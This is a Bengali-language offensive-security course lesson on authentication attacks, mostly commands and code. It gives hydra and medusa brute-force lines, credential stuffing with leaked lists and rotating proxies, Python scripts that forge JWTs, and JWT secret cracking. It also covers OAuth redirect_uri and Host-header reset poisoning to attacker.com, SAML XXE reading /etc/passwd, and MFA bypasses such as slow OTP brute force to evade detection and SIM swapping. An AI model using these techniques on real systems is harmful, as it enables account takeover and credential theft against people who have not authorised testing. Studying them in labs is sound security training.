# ক্লাস ১৩: Authentication Attacks — OAuth, JWT, SAML, MFA Bypass 🔑

> **লেভেল:** Advanced | **সময়:** ৪ ঘণ্টা | **পূর্বশর্ত:** HTTP, web basics, ক্লাস ০৩

---

## 🎯 এই ক্লাসে যা শিখব

- Password brute force ও stuffing
- Session management attacks
- JWT (JSON Web Token) attacks
- OAuth 2.0 vulnerabilities
- SAML attacks
- MFA/2FA bypass
- Password reset vulnerabilities
- Account enumeration

---

## 🔑 Password Attacks

```bash
# ══════════════════════════════════════
# BRUTE FORCE WITH HYDRA
# ══════════════════════════════════════
# HTTP POST form
hydra -l admin -P /usr/share/seclists/Passwords/rockyou.txt \
    target.com http-post-form \
    "/login:username=^USER^&password=^PASS^:Invalid credentials" \
    -t 30 -s 443 -S

# HTTP GET with Basic Auth
hydra -l admin -P rockyou.txt -t 50 target.com http-get /admin

# SSH brute force
hydra -l root -P rockyou.txt -t 4 -s 22 target.com ssh

# FTP
hydra -L users.txt -P passwords.txt target.com ftp

# RDP
hydra -l administrator -P rockyou.txt -t 1 target.com rdp

# Medusa (alternative)
medusa -h target.com -u admin -P rockyou.txt -M http -m DIR:/login -m FORM:username=^USER^&password=^PASS^

# ══════════════════════════════════════
# CREDENTIAL STUFFING
# ══════════════════════════════════════
# Use leaked credentials from dark web databases

# Tools:
# - Snipr (credential stuffing tool)
# - FireProx (rotating proxies via AWS)
# - Burp Intruder (clusterbomb attack)

# Burp Intruder → Clusterbomb:
# Position 1: §username§  (from leaked list)
# Position 2: §password§  (corresponding password)

# ══════════════════════════════════════
# USERNAME ENUMERATION
# ══════════════════════════════════════
# Different response for valid vs invalid username:
# "Invalid username" vs "Invalid password"
# Response time difference (user exists → password check takes time)
# Different redirect URL

# Enumerate with ffuf:
ffuf -u "https://target.com/login" \
    -X POST \
    -d "username=FUZZ&password=wrong" \
    -w /usr/share/seclists/Usernames/Names/names.txt \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -mr "Invalid password"   # match "Invalid password" (valid username!)
```

---

## 🪙 JWT Attacks

```bash
# JWT structure: header.payload.signature (base64url)
# Example:
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoidXNlciJ9.xxx

# Decode (no verification):
echo "eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoidXNlciJ9" | base64 -d
# → {"user":"admin","role":"user"}

# ══════════════════════════════════════
# ATTACK 1: Algorithm confusion (alg:none)
# ══════════════════════════════════════
# Change: {"alg": "HS256"} → {"alg": "none"}
# Remove signature → still accepted by some apps!

python3 - <<'EOF'
import base64
import json

header = {"alg": "none", "typ": "JWT"}
payload = {"user": "admin", "role": "admin"}

def b64encode(data):
    return base64.urlsafe_b64encode(json.dumps(data).encode()).rstrip(b'=').decode()

forged = f"{b64encode(header)}.{b64encode(payload)}."
print(f"Forged JWT: {forged}")
EOF

# ══════════════════════════════════════
# ATTACK 2: HS256 weak secret
# ══════════════════════════════════════
# Crack JWT secret:
hashcat -a 0 -m 16500 jwt_token.txt /usr/share/seclists/Passwords/rockyou.txt
# -m 16500 = JWT HS256 mode

# John the Ripper:
john --wordlist=rockyou.txt jwt.txt --format=HMAC-SHA256

# jwt_tool:
git clone https://github.com/ticarpi/jwt_tool
python3 jwt_tool.py eyJ... -C -d rockyou.txt  # crack

# If secret = "secret123":
python3 jwt_tool.py eyJ... -T -S hs256 -p secret123  # tamper with known key

# ══════════════════════════════════════
# ATTACK 3: RS256 → HS256 confusion
# ══════════════════════════════════════
# App uses RS256 (RSA), but also accepts HS256
# Forge HS256 signed with public key:

python3 - <<'EOF'
import jwt         # pip install pyjwt
import base64

# Get server's public key:
# https://target.com/.well-known/jwks.json
# or https://target.com/api/keys

public_key = open('public_key.pem').read()

payload = {"user": "admin", "role": "admin", "iat": 1700000000}

# Sign with public key as HMAC secret!
token = jwt.encode(payload, public_key, algorithm="HS256")
print(token)
EOF

# ══════════════════════════════════════
# ATTACK 4: JWK injection
# ══════════════════════════════════════
# Inject your own public key in JWT header
# jwt_tool:
python3 jwt_tool.py eyJ... -X i  # inject JWK

# ══════════════════════════════════════
# ATTACK 5: kid (Key ID) SQL/path injection
# ══════════════════════════════════════
# "kid" header used to look up signing key
# If it's used in SQL: kid='; DROP TABLE keys--
# If it's a file path: kid=../../dev/null
# → Empty file → HMAC with empty key = crackable!

python3 jwt_tool.py eyJ... -T   # tamper mode
# Change kid to: /dev/null or ../../dev/null
# Then sign with empty string as key

# ══════════════════════════════════════
# jwt_tool complete usage
# ══════════════════════════════════════
python3 jwt_tool.py eyJ...      # decode
python3 jwt_tool.py eyJ... -T   # tamper interactively
python3 jwt_tool.py eyJ... -X a # test alg:none
python3 jwt_tool.py eyJ... -X i # test JWK inject
python3 jwt_tool.py eyJ... -X s # test RS256→HS256
python3 jwt_tool.py eyJ... -X k # test kid injection
python3 jwt_tool.py eyJ... -C -d wordlist.txt  # crack
```

---

## 🔒 OAuth 2.0 Attacks

```bash
# OAuth flow:
# 1. User clicks "Login with Google"
# 2. App redirects → Google with client_id, redirect_uri, scope
# 3. User approves → Google redirects to app with code
# 4. App exchanges code for access_token
# 5. App uses token to get user info

# ══════════════════════════════════════
# ATTACK 1: Redirect URI manipulation
# ══════════════════════════════════════
# Normal: redirect_uri=https://target.com/callback
# Attack: redirect_uri=https://target.com.evil.com/callback
#         redirect_uri=https://target.com/callback/../attacker
#         redirect_uri=https://target.com%2F@attacker.com

# If accepted: code sent to attacker!

# ══════════════════════════════════════
# ATTACK 2: State parameter CSRF
# ══════════════════════════════════════
# state= prevents CSRF, but if not validated:
# 1. Start OAuth flow, get your code
# 2. Stop before callback
# 3. Victim visits: /callback?code=YOUR_CODE&state=ANYTHING
# → Your account linked to victim's!

# ══════════════════════════════════════
# ATTACK 3: Authorization code reuse
# ══════════════════════════════════════
# Authorization codes should be single-use
# Try replaying the same code:
# GET /callback?code=SAME_CODE_AGAIN

# ══════════════════════════════════════
# ATTACK 4: Access token leakage
# ══════════════════════════════════════
# Token in URL → saved in server logs, browser history
# Check Referer header to see if token leaks

# ══════════════════════════════════════
# ATTACK 5: Scope manipulation
# ══════════════════════════════════════
# Request more scopes than needed:
# scope=email profile → Change to: scope=email profile read:admin

# ══════════════════════════════════════
# ATTACK 6: Open redirect + OAuth
# ══════════════════════════════════════
# If redirect_uri allows open redirect on target:
# redirect_uri=https://target.com/redirect?url=https://attacker.com
# Code → target.com → attacker.com via redirect!
```

---

## 📋 SAML Attacks

```bash
# SAML: XML-based SSO (enterprise single sign on)
# SAML Response: SP ← XML assertion ← IdP

# ══════════════════════════════════════
# ATTACK 1: SAML signature wrapping (XXE)
# ══════════════════════════════════════
# SAML Response signed, but only part is checked
# Add extra malicious element alongside signed element

# Tool: SAML Raider (Burp Extension)
# Intercept SAML response → SAML Raider tab → attack options

# ══════════════════════════════════════
# ATTACK 2: XXE in SAML
# ══════════════════════════════════════
# SAML is XML → XXE possible!
# Base64 decode the SAMLResponse
echo "BASE64_SAML" | base64 -d > saml.xml
# Add DOCTYPE with external entity:
# <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
# Reference &xxe; in assertion

# ══════════════════════════════════════
# ATTACK 3: Golden SAML
# ══════════════════════════════════════
# If you compromise IdP private key:
# Forge ANY SAML assertion for any user!
# Tool: https://github.com/secureworks/whiskeysamlfriends

# ══════════════════════════════════════
# ATTACK 4: SAML message replay
# ══════════════════════════════════════
# SAML assertions have expiry (NotOnOrAfter)
# If expiry not checked → replay old assertion
```

---

## 📱 MFA/2FA Bypass

```bash
# ══════════════════════════════════════
# BYPASS 1: Direct endpoint access
# ══════════════════════════════════════
# Login with valid creds → redirected to /2fa
# Try accessing /dashboard directly (session may be partially valid!)

# ══════════════════════════════════════
# BYPASS 2: Code brute force (if no rate limit)
# ══════════════════════════════════════
# 6-digit = 1,000,000 combos (fast with burp)
# 4-digit = 10,000 combos (trivial!)

# Burp Intruder → Payload type: Numbers
# From: 000000 To: 999999 Step: 1
# Rate: slow to avoid detection

# ══════════════════════════════════════
# BYPASS 3: Code reuse
# ══════════════════════════════════════
# TOTP codes should be single-use
# Try using same code twice

# ══════════════════════════════════════
# BYPASS 4: Leaked code in response
# ══════════════════════════════════════
# Some apps send code in API response (!):
# POST /login → {"code": "123456", "message": "Code sent"}
# Use that code directly!

# ══════════════════════════════════════
# BYPASS 5: Account linking bypass
# ══════════════════════════════════════
# Link another login method (OAuth) before 2FA prompt
# New login method → 2FA not required?

# ══════════════════════════════════════
# BYPASS 6: SIM swap / SS7 attack
# ══════════════════════════════════════
# Intercept SMS via SS7 vulnerabilities
# Or social engineer telecom provider

# ══════════════════════════════════════
# BYPASS 7: Backup codes
# ══════════════════════════════════════
# If app shows backup codes only once during setup:
# Find old screenshots, downloads, emails

# ══════════════════════════════════════
# BYPASS 8: Skip 2FA via API
# ══════════════════════════════════════
# POST /api/v1/auth/verify-2fa
# Try: {"code": null} or {"code": ""} or remove param entirely
```

---

## 🔄 Password Reset Vulnerabilities

```bash
# ══════════════════════════════════════
# ATTACK 1: Host header injection
# ══════════════════════════════════════
# Password reset email contains link based on Host header
# Change Host: header → link in email goes to your server!

POST /reset-password
Host: attacker.com   ← Change this!
email=victim@example.com

# Email: "Click to reset: http://attacker.com/reset?token=abc123"
# Victim clicks → you get the token → reset their password

# ══════════════════════════════════════
# ATTACK 2: Token predictability
# ══════════════════════════════════════
# Weak reset tokens (timestamp-based, sequential):
# Request token for attacker → get: 1234
# Request token for victim → get: 1235
# Token is sequential! +1

# ══════════════════════════════════════
# ATTACK 3: Token reuse
# ══════════════════════════════════════
# Request multiple tokens → old ones still valid?
# Try: token from 1 hour ago

# ══════════════════════════════════════
# ATTACK 4: Token in referer
# ══════════════════════════════════════
# Reset URL: /reset?token=abc123
# Victim visits → clicks link on page
# Referer header sent to external site: token exposed!

# ══════════════════════════════════════
# ATTACK 5: User-controlled token validation
# ══════════════════════════════════════
# POST /reset
# {"token": "abc123", "email": "victim@example.com"}
# Change email to your own: "email": "attacker@example.com"
# If token valid → reset attacker's account?

# ══════════════════════════════════════
# ATTACK 6: Race condition
# ══════════════════════════════════════
# Request two resets simultaneously → same token assigned?
# Both can be used at same time?
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Check all auth parameters with Burp
# Remove: Authorization header → 401 or 200?
# Change: admin → Admin (case sensitivity)
# Add: X-Forwarded-For: 127.0.0.1 (IP whitelist bypass)
# Add: X-Admin: true

# Tip 2: JWT decode tool
# jwt.io (online decoder)
# Or:
echo "eyJhbGciOiJIUzI1NiJ9" | base64 -d  # header
echo "eyJ1c2VyIjoiYWRtaW4ifQ" | base64 -d  # payload

# Tip 3: Intercept OAuth in Burp
# Enable Proxy → Intercept
# "Login with Google" → see redirect_uri → modify → Forward

# Tip 4: Session token analysis
# Get multiple tokens → compare for patterns
# Check entropy: python3 -c "import math; data='token'; print(math.log2(len(set(data)) ** len(data)))"

# Tip 5: Account takeover via email case sensitivity
# Register: Admin@target.com
# App creates admin@target.com account
# Login: ADMIN@target.com → lowercase match → get admin!
```

---

## ✅ চেকলিস্ট

- [ ] JWT decode, tamper ও forge করেছি (alg:none)
- [ ] HS256 JWT secret crack করেছি (hashcat)
- [ ] OAuth redirect_uri manipulation ব্যবহার করেছি
- [ ] Password reset host header injection করেছি
- [ ] 2FA bypass (direct endpoint access) করেছি
- [ ] Rate limiting bypass করে OTP brute force করেছি
- [ ] PortSwigger Auth Labs complete করেছি
